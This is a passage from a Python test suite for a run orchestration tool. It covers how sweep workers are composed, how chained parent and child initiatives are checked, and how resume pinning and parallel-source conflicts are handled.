        run_id=RUN_ID,
        prompting=False,
        decisions_only=False,
        max_bundles=None,
        repeat=None,
        max_cycles=None,
        trigger="cli",
        make_adapters=_accepting_adapters,
        sweep_engine_cls=_CapturingEngine,
        trusted_config_digest="deadbeef",
        plugin_grants=grants,
    )

    assert grants_digest(grants) != grants_digest(GrantSet.empty())  # premise
    stamp = runs.read_trusted_grants_digest(tmp_path, composed.run_id)
    assert stamp == (grants_digest(grants), None)


def test_compose_sweep_worker_stamps_the_seed_and_forces_one_bundle(project_v7, monkeypatch):
    """With `worker=` the sweep is a parallel fan-out worker of a v7 sweep: the
    store topology, tree pins and target come from the seed verbatim (the
    topology is re-classified never), the bundle key rides `story_filter` with
    `max_stories = 1`, the `worker_*` pins are stamped, and the caller's options
    are overridden to one unprompted, non-repeating cycle of one bundle under the
    trigger ``worker`` -- what `sweep.json` freezes and its digest pins.

    Ablation (performed): drop the `if worker is not None:` option overrides at
    the top of `compose_sweep` -> the caller's options reached `sweep.json` and
    the engine and this FAILED; route a worker through `_run_store_topology` (drop
    the worker arm of the topology choice) -> the patched classifier raised and
    this FAILED."""
    from bmad_loop.workerrun import WorkerSeed

    def no_classification(*_a, **_k):
        raise AssertionError("a worker re-classified its coordinator's store topology")

    monkeypatch.setattr(runsetup, "_run_store_topology", no_classification)
    paths = bmadconfig.load_paths(project_v7.project, want_tickets=True)
    assert paths.era == "v7"  # premise: the v7 arm would classify
    seed = WorkerSeed(
        worker_of="20990101-000000-c0de",
        unit="dw-fix-things",
        base="b" * 40,
        slot=2,
        slots=3,
        target_branch="integration/main",
        initiative="initiative-pinned",
        initiative_folder="/pinned/folder",
        parent_initiative="initiative-parent",
        store_topology={"layout": "T1", "pinned": "by-the-coordinator"},
    )
    composed = runsetup.compose_sweep(
        project=project_v7.project,
        paths=paths,
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        prompting=True,
        decisions_only=True,
        max_bundles=7,
        repeat=True,
        max_cycles=5,
        trigger="cli",
        make_adapters=_accepting_adapters,
        sweep_engine_cls=_CapturingEngine,
        trusted_config_digest="deadbeef",
        worker=seed,
    )

    sweep_bytes = (composed.run_dir / "sweep.json").read_bytes()
    options = json.loads(sweep_bytes.decode("utf-8"))
    assert options["trigger"] == "worker"
    assert (options["prompting"], options["decisions_only"], options["repeat"]) == (
        False,
        False,
        False,
    )
    assert (options["max_bundles"], options["max_cycles"]) == (1, 1)
    kw = composed.engine.kwargs
    assert (kw["prompting"], kw["decisions_only"], kw["repeat"]) == (False, False, False)
    assert (kw["max_bundles"], kw["max_cycles"]) == (1, 1)
    state = load_state(composed.run_dir)
    assert state.run_type == "sweep"
    assert state.sweep_options_digest == hashlib.sha256(sweep_bytes).hexdigest()
    assert state.store_topology == {"layout": "T1", "pinned": "by-the-coordinator"}
    assert (state.initiative, state.initiative_folder) == ("initiative-pinned", "/pinned/folder")
    assert state.parent_initiative == "initiative-parent"
    assert state.target_branch == "integration/main"
    assert (state.story_filter, state.max_stories) == ("dw-fix-things", 1)
    assert (state.worker_of, state.worker_slot, state.worker_slots) == (
        "20990101-000000-c0de",
        2,
        3,
    )
    assert state.worker_base == "b" * 40
    (start,) = [e for e in composed.journal.entries() if e["kind"] == "run-start"]
    assert start["trigger"] == "worker"


def _parent_breakdown(project_v7):
    return project_v7.initiative_folder / "tickets" / "tickets.toml"


def _list_children(project_v7, *slugs):
    """Make the template's initiative a parent listing ``slugs`` as its
    `[[initiative]]` children, as compose_run's membership check reads it."""
    rows = "".join(
        f'\n[[initiative]]\nid = {i}\nslug = "{slug}"\ntitle = "{slug}"\n'
        for i, slug in enumerate(slugs, 1)
    )
    breakdown = _parent_breakdown(project_v7)
    breakdown.write_text(breakdown.read_text(encoding="utf-8") + rows, encoding="utf-8")


def _compose_chained_run(project_v7, paths, parent):
    return runsetup.compose_run(
        project=project_v7.project,
        paths=paths,
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        epic_filter=None,
        story_filter=None,
        max_stories=None,
        source=worksource.SOURCE_TICKETS,
        spec_folder="",
        sweep_factory=lambda _trigger, *, started: None,
        make_adapters=_accepting_adapters,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        tickets_engine_cls=_CapturingEngine,
        trusted_config_digest="deadbeef",
        parent_initiative=parent,
    )


def test_compose_run_records_a_chained_childs_parent_on_the_childs_paths(project_v7):
    """A chained child run records its parent and pins the CHILD as its initiative
    and folder, the shape `runs.paths_for_state` re-roots on at resume.

    ABLATION (performed): drop `parent_initiative=` from compose_run's
    `build_run_state` call and this FAILS."""
    child_paths, child_folder = _chained_child_paths(project_v7)
    _list_children(project_v7, CHILD)
    composed = _compose_chained_run(project_v7, child_paths, project_v7.initiative)
    state = load_state(composed.run_dir)
    assert state.parent_initiative == project_v7.initiative
    assert state.initiative == CHILD
    assert state.initiative_folder == str(child_folder)
    assert composed.engine.kwargs["state"].parent_initiative == project_v7.initiative
    assert composed.engine.kwargs["paths"] is child_paths


@pytest.mark.parametrize("rooted", ["parent", "off-v7"])
def test_compose_run_refuses_a_parent_without_child_rooted_paths(project_v7, rooted):
    """A parent handed with paths that are not rooted on one of its children — the
    parent's own, or a project off v7 — raises before a run dir is published."""
    if rooted == "parent":
        paths = bmadconfig.load_paths(project_v7.project)
    else:
        paths = _fake_paths(project_v7.project)
    with pytest.raises(ValueError, match="needs paths rooted on one of its child initiatives"):
        _compose_chained_run(project_v7, paths, project_v7.initiative)
    runs_dir = project_v7.project / runs.RUNS_DIR
    assert not runs_dir.exists() or not any(runs_dir.iterdir())


@pytest.mark.parametrize("parent", ["unlisted", "no-children-table", "unreadable"])
def test_compose_run_refuses_a_child_its_parent_does_not_list(project_v7, parent):
    """Child-rooted paths are not enough: the child must be one the parent's
    `[[initiative]]` table lists. A parent listing other children, one with no
    such table, or one whose table cannot be read raises before a run dir is
    published, naming the parent and the child.

    ABLATION (performed): drop the membership check from `_chained_child_refusal`
    and this FAILS."""
    child_paths, _ = _chained_child_paths(project_v7)
    if parent == "unlisted":
        _list_children(project_v7, "initiative-other")
    elif parent == "unreadable":
        _parent_breakdown(project_v7).write_text("[[initiative]\n", encoding="utf-8")
    with pytest.raises(ValueError) as refused:
        _compose_chained_run(project_v7, child_paths, project_v7.initiative)
    message = str(refused.value)
    assert repr(project_v7.initiative) in message and repr(CHILD) in message
    expected = {
        "unlisted": "lists initiative-other",
        "no-children-table": "lists no `[[initiative]]` children",
        "unreadable": "TOMLDecodeError",
    }[parent]
    assert expected in message
    runs_dir = project_v7.project / runs.RUNS_DIR
    assert not runs_dir.exists() or not any(runs_dir.iterdir())


@pytest.mark.parametrize("live", ["parent", "other", "child", "unset"])
def test_chained_sweep_resume_is_pinned_to_the_parent(project_v7, monkeypatch, live):
    """A chained child's sweep resumes only while the live config names its
    parent: the resume judges the loaded paths (`_prepare_resume_locked`), then
    `compose_resume` the re-rooted ones. A config naming another initiative, the
    child itself, or none is refused with the parent to restore, before any
    session is killed.

    ABLATION (performed): make the conflict compare only `state.initiative`
    against the live value and the parent row is refused while the child row
    composes."""
    from conftest import V7_USER_CONFIG_REL

    project = project_v7.project
    parent = project_v7.initiative
    composed, _child_folder = _compose_chained_sweep(project_v7)
    state = load_state(composed.run_dir)
    (project_v7.output_folder / "other").mkdir()
    value = {"parent": parent, "other": "other", "child": CHILD, "unset": None}[live]
    (project / V7_USER_CONFIG_REL).write_text(
        "[core]\n" + (f'active_initiative = "{value}"\n' if value else ""), encoding="utf-8"
    )
    killed: list[str] = []
    monkeypatch.setattr(runs, "kill_session", killed.append)

    loaded = bmadconfig.load_paths(project, want_tickets=runs.resolves_as_tickets(state))
    conflict = runsetup.sweep_initiative_conflict(state, loaded)
    if live != "parent":
        assert conflict is not None
        assert f"child initiative {CHILD!r} of parent initiative {parent!r}" in conflict
        assert f"set `[core] active_initiative` back to {parent!r}" in conflict
        assert "start a new sweep" in conflict
        assert killed == []
        return
    assert conflict is None
    run_paths = runs.paths_for_state(loaded, state)

    def resume(paths):
        return runsetup.compose_resume(
            project=project,
            paths=paths,
            run_dir=composed.run_dir,
            state=state,
            policy=policy_mod.loads(""),
            journal=Journal(composed.run_dir),
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=_accepting_adapters,
            engine_cls=_CapturingEngine,
            stories_engine_cls=_CapturingEngine,
            sweep_engine_cls=_CapturingEngine,
        )

    # the backstop refuses the loaded (parent-rooted) paths handed in un-re-rooted
    with pytest.raises(runsetup.SweepPinError, match=f"rooted on initiative {parent!r}"):
        resume(loaded)
    assert killed == []
    engine = resume(run_paths).engine
    assert engine.kwargs["paths"].deferred_work == run_paths.initiative_folder / "deferred-work.md"
    assert run_paths.initiative_folder.name == CHILD


def test_sweep_initiative_conflict_judges_a_chained_sweep_by_which_paths_it_gets(project_v7):
    """Loaded paths pass only while they name the parent; re-rooted paths only
    while they are rooted on the child. Loaded paths of a config naming the child
    look re-rooted, so the kind is the caller's to name, never inferred. An
    unchained sweep is judged the same either way."""
    loaded = bmadconfig.load_paths(project_v7.project)
    parent = project_v7.initiative
    rerooted = loaded.with_initiative(CHILD)
    sweep = RunState(
        run_id=RUN_ID,
        project=str(project_v7.project),
        started_at="now",
        run_type="sweep",
        initiative=CHILD,
        parent_initiative=parent,
    )
    judge = runsetup.sweep_initiative_conflict
    assert judge(sweep, loaded) is None
    assert judge(sweep, rerooted, rerooted=True) is None
    # the re-rooted (child's) paths judged as loaded: the live value is not the parent
    assert "the active initiative is now 'initiative-child'" in (judge(sweep, rerooted) or "")
    # the loaded (parent's) paths judged as re-rooted: not rooted on the child
    assert f"rooted on initiative {parent!r}" in (judge(sweep, loaded, rerooted=True) or "")
    misfiled = dataclasses.replace(rerooted, initiative_folder=loaded.initiative_folder)
    assert judge(sweep, misfiled, rerooted=True) is not None
    v6 = _fake_paths(project_v7.project)
    for kind in (False, True):
        assert f"back to {parent!r}" in (judge(sweep, v6, rerooted=kind) or "")
    unchained = dataclasses.replace(sweep, initiative=parent, parent_initiative=None)
    for kind in (False, True):
        assert judge(unchained, loaded, rerooted=kind) is None
        assert judge(unchained, rerooted, rerooted=kind) == judge(unchained, rerooted)


def test_parallel_source_conflict_judges_a_sweep_only_on_its_stranded_units():
    """A sweep persists no work source and may be a chained parent's run-end
    sweep, yet it fans bundles out to worker runs too: `parallel_source_conflict`
    refuses a sweep only for parallel units not landed under an `[scm]` config
    that cannot coordinate them (the refusal names the units), never for its
    defaulted source or its `parent_initiative` at max_parallel 2.

    Ablation (performed): restore the `run_type != "story"` early return ->
    the stranded sweep is waved through (None) and this FAILED."""
    workers = {
        "dw-fix-a": {"run_id": "w1", "slot": 1, "dispatch_seq": 1, "state": "running"},
        "dw-fix-b": {"run_id": "w2", "slot": 2, "dispatch_seq": 2, "state": "built"},
    }
    stranded = RunState(
        run_id="s1",
        project="p",
        started_at="now",
        run_type="sweep",
        workers=workers,
        integration_queue=["dw-fix-b"],
    )
    clean = RunState(run_id="s2", project="p", started_at="now", run_type="sweep")
    chained = RunState(
        run_id="s3", project="p", started_at="now", run_type="sweep", parent_initiative="shop"
    )
    parallel = policy_mod.ScmPolicy(
        isolation="worktree", branch_per="story", merge_strategy="merge", max_parallel=2
    )
    assert clean.source != worksource.SOURCE_TICKETS  # premise: the defaulted source

    refusal = runsetup.parallel_source_conflict(stranded, policy_mod.ScmPolicy(isolation="none"))
    assert refusal is not None
    assert refusal.startswith("run s1: its parallel units ")
    assert "dw-fix-a" in refusal and "dw-fix-b" in refusal and "not landed yet" in refusal
    assert runsetup.parallel_source_conflict(stranded, parallel) is None
    for scm in (parallel, policy_mod.ScmPolicy(isolation="none", max_parallel=2)):
        assert runsetup.parallel_source_conflict(clean, scm) is None
        assert runsetup.parallel_source_conflict(chained, scm) is None
